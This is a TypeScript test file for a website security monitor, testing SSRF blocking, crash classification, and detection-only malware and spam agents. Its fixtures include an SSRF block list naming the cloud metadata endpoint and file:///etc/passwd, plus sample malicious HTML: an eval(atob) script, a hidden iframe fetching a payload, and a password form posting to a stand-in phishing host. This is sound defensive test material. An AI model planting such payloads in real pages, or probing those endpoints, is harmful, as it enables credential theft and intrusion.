import test from 'node:test';
import assert from 'node:assert/strict';
import http from 'node:http';
import type { AddressInfo } from 'node:net';
import {
  extractUrlsFromMessage,
  isPrivateOrReservedIp,
  validateUrlSyntaxAndHost,
  probeWebsiteSafely,
} from './urlSecurity.ts';
import {
  classifyWebsiteCrash,
  computeContentFingerprint,
  evaluateWebsiteAutoRepairPolicy,
  runMalwareDetectionAgent,
  runPassiveMalwareInspection,
  runSpamDetectionAgent,
} from '../agents/websiteSecurityAgents.ts';
import {
  deleteAuthorizedWebsite,
  registerAuthorizedWebsite,
  runWebsiteUrlInvestigation,
  updateAuthorizedWebsite,
  verifyAuthorizedWebsiteOwnership,
} from '../agents/websiteInvestigationOrchestrator.ts';
import { sentinelStore } from '../store/sentinelStore.ts';
import type {
  AuthorizedWebsiteConfig,
  DnsCheckResult,
  HttpCheckResult,
  SecurityHeadersResult,
  TlsCheckResult,
} from '../../shared/types.ts';

const EMPTY_HEADERS: SecurityHeadersResult = {
  present: ['content-security-policy'],
  missing: [],
  warnings: [],
  serverHeader: null,
  xPoweredBy: null,
  contentType: 'text/html',
};

const OK_HTTP: HttpCheckResult = {
  reachable: true,
  statusCode: 200,
  statusText: 'OK',
  finalUrl: 'https://example.com/',
  responseTimeMs: 140,
  contentType: 'text/html',
  contentLengthBytes: 500,
  truncated: false,
  redirectChain: [],
  redirectLoopDetected: false,
  errorCode: null,
  errorMessage: null,
};

test('extractUrlsFromMessage extracts http/https URLs cleanly and ignores punctuation', () => {
  assert.deepEqual(extractUrlsFromMessage('Please inspect https://example.com/status?v=1.'), [
    'https://example.com/status?v=1',
  ]);
  assert.deepEqual(extractUrlsFromMessage('No links in this message at all'), []);
});

test('SSRF validator blocks private IPs, metadata endpoints, embedded credentials, and non-HTTP schemes', () => {
  const blockedIps = [
    '127.0.0.1',
    '10.0.0.5',
    '172.16.12.1',
    '192.168.1.10',
    '169.254.169.254',
    '100.64.0.1',
    '0.0.0.0',
    '::1',
    'fe80::1',
    'fc00::1',
    '::ffff:127.0.0.1',
    '::ffff:169.254.169.254',
  ];
  for (const ip of blockedIps) {
    assert.equal(isPrivateOrReservedIp(ip), true, `Expected ${ip} to be blocked`);
  }
  assert.equal(isPrivateOrReservedIp('93.184.216.34'), false);
  assert.equal(isPrivateOrReservedIp('2606:2800:220:1:248:1893:25c8:1946'), false);

  const blockedUrls = [
    'http://localhost:3000',
    'http://127.0.0.1/admin',
    'http://169.254.169.254/latest/meta-data/',
    'http://user:pass@example.com/',
    'file:///etc/passwd',
    'javascript:alert(1)',
    'http://service.internal/health',
    'http://metadata.google.internal/',
  ];
  for (const u of blockedUrls) {
    const res = validateUrlSyntaxAndHost(u);
    assert.equal(res.valid, false, `Expected ${u} to be rejected`);
  }

  const valid = validateUrlSyntaxAndHost('https://example.com/path');
  assert.equal(valid.valid, true);
});

test('classifyWebsiteCrash distinguishes Healthy, DNS failure, HTTP 503, HTTP 404, slow responses, and soft crash pages', () => {
  const okDns: DnsCheckResult = {
    status: 'RESOLVED',
    hostname: 'example.com',
    ipv4: ['93.184.216.34'],
    ipv6: [],
    cnames: [],
    resolutionTimeMs: 12,
    error: null,
  };
  const okTls: TlsCheckResult = {
    status: 'VALID',
    protocol: 'TLSv1.3',
    cipher: 'TLS_AES_256_GCM_SHA384',
    authorized: true,
    authorizationError: null,
    subject: 'example.com',
    issuer: 'DigiCert',
    validFrom: new Date().toISOString(),
    validTo: new Date(Date.now() + 90 * 86400_000).toISOString(),
    daysRemaining: 90,
    error: null,
  };

  const healthy = classifyWebsiteCrash({
    websiteUrl: 'https://example.com/',
    dns: okDns,
    tls: okTls,
    http: OK_HTTP,
    responseBody: '<html><body><h1>Example Domain</h1></body></html>',
    correlatedIncidents: [],
  });
  assert.equal(healthy.isCrashDetected, false);
  assert.equal(healthy.classification, 'HEALTHY');

  const crash503 = classifyWebsiteCrash({
    websiteUrl: 'https://example.com/',
    dns: okDns,
    tls: okTls,
    http: { ...OK_HTTP, statusCode: 503, statusText: 'Service Unavailable' },
    responseBody: '503 Service Temporarily Unavailable',
    correlatedIncidents: [],
  });
  assert.equal(crash503.isCrashDetected, true);
  assert.equal(crash503.classification, 'BACKEND_UNAVAILABLE');
  assert.equal(crash503.autoRepairEligibleCategory, true);

  const err404 = classifyWebsiteCrash({
    websiteUrl: 'https://example.com/',
    dns: okDns,
    tls: okTls,
    http: { ...OK_HTTP, statusCode: 404, statusText: 'Not Found' },
    responseBody: 'Page Not Found',
    correlatedIncidents: [],
  });
  assert.equal(err404.isDegraded, true);
  assert.equal(err404.classification, 'FRONTEND_ERROR');

  const softCrash = classifyWebsiteCrash({
    websiteUrl: 'https://example.com/',
    dns: okDns,
    tls: okTls,
    http: OK_HTTP,
    responseBody: '<html><body>Application Error: a client-side exception has occurred</body></html>',
    correlatedIncidents: [],
  });
  assert.equal(softCrash.isCrashDetected, true);
  assert.equal(softCrash.classification, 'FRONTEND_ERROR');

  const slow = classifyWebsiteCrash({
    websiteUrl: 'https://example.com/',
    dns: okDns,
    tls: okTls,
    http: { ...OK_HTTP, responseTimeMs: 4200 },
    responseBody: '<html><body>Slow page</body></html>',
    correlatedIncidents: [],
  });
  assert.equal(slow.isDegraded, true);
  assert.equal(slow.classification, 'RESPONDING_SLOWLY');
});

test('Malware Detection Agent detects passive threats and strictly enforces DETECTION_ONLY policy', async () => {
  const maliciousHtml = `
    <html>
      <body>
        <script>eval(atob("YWxlcnQoMSk="));</script>
        <iframe src="https://evil-cdn.invalid/payload" style="display:none;width:0;height:0"></iframe>
        <a href="https://downloads.invalid/invoice-update.exe">Download Invoice</a>
        <form action="https://phish-collect.invalid/steal"><input type="password" name="pwd" /></form>
      </body>
    </html>
  `;
  const passive = runPassiveMalwareInspection({
    websiteUrl: 'https://target.example/',
    finalUrl: 'https://target.example/',
    responseBody: maliciousHtml,
    http: OK_HTTP,
    securityHeaders: EMPTY_HEADERS,
  });
  assert.ok(passive.length >= 3, 'Expected multiple passive malware indicators');

  const report = await runMalwareDetectionAgent({
    websiteUrl: 'https://target.example/',
    finalUrl: 'https://target.example/',
    responseBody: maliciousHtml,
    http: OK_HTTP,
    securityHeaders: EMPTY_HEADERS,
  });

  assert.equal(report.policy, 'DETECTION_ONLY');
  assert.equal(report.autoRepairAllowed, false);
  assert.equal(report.autoRepairTriggered, false);
  assert.ok(report.status === 'Malware Suspected' || report.status === 'Malware Detected');
  assert.ok(report.findings.length >= 3);
});

test('Spam Detection Agent detects hidden links, SEO spam, baseline tampering and enforces DETECTION_ONLY policy', () => {
  const cleanHtml = '<html><head><title>Acme Store</title></head><body><a href="/about">About</a></body></html>';
  const baseline = computeContentFingerprint(cleanHtml);

  const spamHtml = `
    <html>
      <head>
        <title>Cheap Casino Bonus</title>
        <meta http-equiv="refresh" content="0;url=https://spam-redirect.invalid/offer" />
      </head>
      <body>
        <div style="display:none">
          <a href="https://spam1.invalid">buy viagra online casino</a>
          <a href="https://spam2.invalid">cheap cialis bonus</a>
        </div>
        <p>cheap payday loans crypto giveaway jackpot slots online casino cialis buy viagra</p>
        <script src="https://popads.net/script.js"></script>
      </body>
    </html>
  `;

  const report = runSpamDetectionAgent({
    websiteUrl: 'https://acme.example/',
    finalUrl: 'https://acme.example/',
    responseBody: spamHtml,
    authorizedBaseline: {
      baselineContentHash: baseline.hash,
      baselineTitle: baseline.title,
      baselineLinkCount: baseline.externalLinkCount,
    },
  });

  assert.equal(report.policy, 'DETECTION_ONLY');
  assert.equal(report.autoRepairAllowed, false);
  assert.equal(report.autoRepairTriggered, false);
  assert.ok(report.status === 'Spam Suspected' || report.status === 'Spam Detected');
  assert.equal(report.baselineComparison.changed, true);
  assert.ok(report.findings.some((f) => f.classification === 'HIDDEN_SPAM_LINKS'));
  assert.ok(report.findings.some((f) => f.classification === 'UNAUTHORIZED_REDIRECT'));
});

test('Separation of Duties: unverified crashes require authorization and Malware/Spam NEVER trigger Auto-Repair even on verified sites', () => {
  const verifiedSite: AuthorizedWebsiteConfig = {
    id: 'site_test',
    url: 'https://verified.example/',
    origin: 'https://verified.example',
    hostname: 'verified.example',
    mode: 'LIVE',
    ownershipStatus: 'VERIFIED',
    verificationMethod: 'HTTP_WELL_KNOWN',
    verificationToken: 'sentinel-verify=abc',
    verifiedAt: new Date().toISOString(),
    verificationDetails: 'Verified',
    autoRepairEnabled: true,
    allowedOperations: ['RESTART_SERVICE', 'TRIGGER_RECOVERY_WEBHOOK'],
    targetInfrastructure: 'Prod Cluster',
    recoveryEndpointUrl: 'https://ops.verified.example/recover',
    rollbackEndpointUrl: '',
    hasRecoverySecret: true,
    monitoringEnabled: false,
    monitoringIntervalSec: 300,
    lastCheckedAt: null,
    lastStatus: null,
    baselineContentHash: null,
    baselineTitle: null,
    baselineLinkCount: null,
    createdAt: new Date().toISOString(),
    updatedAt: new Date().toISOString(),
  };

  const unverifiedCrash = evaluateWebsiteAutoRepairPolicy({
    authorizedSite: { ...verifiedSite, ownershipStatus: 'UNVERIFIED' },
    githubConnected: false,
    crashReport: {
      isCrashDetected: true,
      isDegraded: false,
      classification: 'BACKEND_UNAVAILABLE',
      severity: 'CRITICAL',
      summary: 'HTTP 503',
      evidence: ['HTTP 503'],
      correlatedIncidentIds: [],
      httpStatus: 503,
      responseTimeMs: 80,
      autoRepairEligibleCategory: true,
      detectedAt: new Date().toISOString(),
    },
    malwareReport: {
      policy: 'DETECTION_ONLY',
      autoRepairAllowed: false,
      autoRepairTriggered: false,
      status: 'Healthy',
      summary: 'Clean',
      providerStatuses: [],
      findings: [],
      scannedAt: new Date().toISOString(),
    },
    spamReport: {
      policy: 'DETECTION_ONLY',
      autoRepairAllowed: false,
      autoRepairTriggered: false,
      status: 'Healthy',
      summary: 'Clean',
      findings: [],
      baselineComparison: { hasBaseline: false, changed: false, summary: '' },
      scannedAt: new Date().toISOString(),
    },
  });
  assert.equal(unverifiedCrash.eligibleForAutonomousExecution, false);
  assert.equal(unverifiedCrash.repairEligibility, 'AUTHORIZATION_REQUIRED');

  const verifiedMalwareOnly = evaluateWebsiteAutoRepairPolicy({
    authorizedSite: verifiedSite,
    githubConnected: false,
    crashReport: {
      isCrashDetected: false,
      isDegraded: false,
      classification: 'HEALTHY',
      severity: 'LOW',
      summary: 'Healthy',
      evidence: [],
      correlatedIncidentIds: [],
      httpStatus: 200,
      responseTimeMs: 90,
      autoRepairEligibleCategory: false,
      detectedAt: new Date().toISOString(),
    },
    malwareReport: {
      policy: 'DETECTION_ONLY',
      autoRepairAllowed: false,
      autoRepairTriggered: false,
      status: 'Malware Detected',
      summary: 'Malware found',
      providerStatuses: [],
      findings: [
        {
          id: 'm1',
          websiteUrl: 'https://verified.example/',
          detectionTimestamp: new Date().toISOString(),
          threatCategory: 'MALWARE',
          severity: 'CRITICAL',
          suspiciousIndicator: 'Malicious payload',
          evidence: 'Found',
          detectionSource: 'Passive Content Inspector',
          confidenceLevel: 'HIGH',
          recommendedHumanAction: 'Inspect manually',
        },
      ],
      scannedAt: new Date().toISOString(),
    },
    spamReport: {
      policy: 'DETECTION_ONLY',
      autoRepairAllowed: false,
      autoRepairTriggered: false,
      status: 'Healthy',
      summary: 'Clean',
      findings: [],
      baselineComparison: { hasBaseline: false, changed: false, summary: '' },
      scannedAt: new Date().toISOString(),
    },
  });
  assert.equal(verifiedMalwareOnly.eligibleForAutonomousExecution, false);
  assert.equal(verifiedMalwareOnly.repairEligibility, 'DETECTION_ONLY_SECURITY');
});

test('End-to-end real autonomous crash recovery: HTTP 503 -> Verified Ownership -> Real Webhook -> HTTP 200 Repaired', async () => {
  let healthy = false;
  let verificationTokenToServe = '';
  let recoveryWebhookCalled = false;
  let receivedAuthHeader = '';

  const server = http.createServer((req, res) => {
    if (req.url === '/.well-known/sentinel-verify.txt') {
      res.writeHead(200, { 'Content-Type': 'text/plain' });
      res.end(verificationTokenToServe);
      return;
    }
    if (req.url === '/ops/recover' && req.method === 'POST') {
      recoveryWebhookCalled = true;
      receivedAuthHeader = String(req.headers.authorization || '');
      healthy = true;
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ ok: true, action: 'service_restarted', snapshotRef: 'snap_test_01' }));
      return;
    }
    if (!healthy) {
      res.writeHead(503, { 'Content-Type': 'text/html' });
      res.end('<html><head><title>503 Service Unavailable</title></head><body>Backend pool crashed</body></html>');
      return;
    }
    res.writeHead(200, { 'Content-Type': 'text/html' });
    res.end('<html><head><title>Healthy App</title></head><body><h1>All systems operational</h1></body></html>');
  });

  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', () => resolve()));
  server.unref();
  const { port } = server.address() as AddressInfo;
  const targetUrl = `http://127.0.0.1:${port}/`;
  const recoveryUrl = `http://127.0.0.1:${port}/ops/recover`;

  let registeredId: string | null = null;
  let createdScanId: string | null = null;
  let createdIncidentId: string | null = null;
  try {
    // Clean up any leftover 127.0.0.1 test registration from an aborted previous run
    for (const leftover of sentinelStore.getState().authorizedWebsites.filter((w) => w.hostname === '127.0.0.1')) {
      deleteAuthorizedWebsite(leftover.id, 'test-cleanup@sentinel');
    }

    // Ensure SSRF probe blocks this local URL by default when allowPrivateForTest is NOT set
    const blockedProbe = await probeWebsiteSafely(targetUrl);
    assert.equal(blockedProbe.blocked, true);
    assert.ok(blockedProbe.blockReason && /private|loopback|blocked|restricted/i.test(blockedProbe.blockReason));

    const reg = registerAuthorizedWebsite({
      url: targetUrl,
      mode: 'LIVE',
      verificationMethod: 'HTTP_WELL_KNOWN',
      targetInfrastructure: 'Local Test Harness',
      recoveryEndpointUrl: recoveryUrl,
      recoverySecret: 'test-recovery-secret-123',
      allowedOperations: ['RESTART_SERVICE', 'TRIGGER_RECOVERY_WEBHOOK'],
      autoRepairEnabled: false,
      actor: 'test@sentinel',
      allowPrivateForTest: true,
    });
    registeredId = reg.id;
    verificationTokenToServe = reg.verificationToken;

    // Live HTTP verification of /.well-known/sentinel-verify.txt
    const verifyRes = await verifyAuthorizedWebsiteOwnership(registeredId, 'test@sentinel', {
      allowPrivateForTest: true,
    });
    assert.equal(verifyRes.verified, true, verifyRes.message);
    assert.equal(verifyRes.website.ownershipStatus, 'VERIFIED');

    // Enable autonomous crash recovery after verification
    updateAuthorizedWebsite(registeredId, { autoRepairEnabled: true }, 'test@sentinel');

    // Run full investigation while target server returns HTTP 503
    const report = await runWebsiteUrlInvestigation({
      url: targetUrl,
      mode: 'LIVE',
      actor: 'test@sentinel',
      allowPrivateForTest: true,
    });
    createdScanId = report.scanId;
    createdIncidentId = report.incidentId;

    assert.equal(report.crashReport.isCrashDetected, true);
    assert.equal(report.crashReport.classification, 'BACKEND_UNAVAILABLE');
    assert.equal(recoveryWebhookCalled, true);
    assert.equal(receivedAuthHeader, 'Bearer test-recovery-secret-123');
    assert.equal(report.autoRepairExecution.executed, true);
    assert.equal(report.autoRepairExecution.repairStatus, 'SUCCEEDED');
    assert.equal(report.autoRepairExecution.verificationResult?.recovered, true);
    assert.equal(report.autoRepairExecution.verificationResult?.httpStatus, 200);
    assert.equal(report.overallStatus, 'Repaired');
    assert.equal(report.malwareReport.policy, 'DETECTION_ONLY');
    assert.equal(report.spamReport.policy, 'DETECTION_ONLY');
  } finally {
    if (registeredId) {
      deleteAuthorizedWebsite(registeredId, 'test@sentinel');
    }
    const st = sentinelStore.getState();
    if (createdScanId) {
      st.websiteScans = st.websiteScans.filter((s) => s.scanId !== createdScanId);
    }
    if (createdIncidentId) {
      st.incidents = st.incidents.filter((i) => i.id !== createdIncidentId);
      st.fixHistory = st.fixHistory.filter((f) => f.incidentId !== createdIncidentId);
    }
    sentinelStore.save();
    await new Promise<void>((resolve) => server.close(() => resolve()));
  }
});
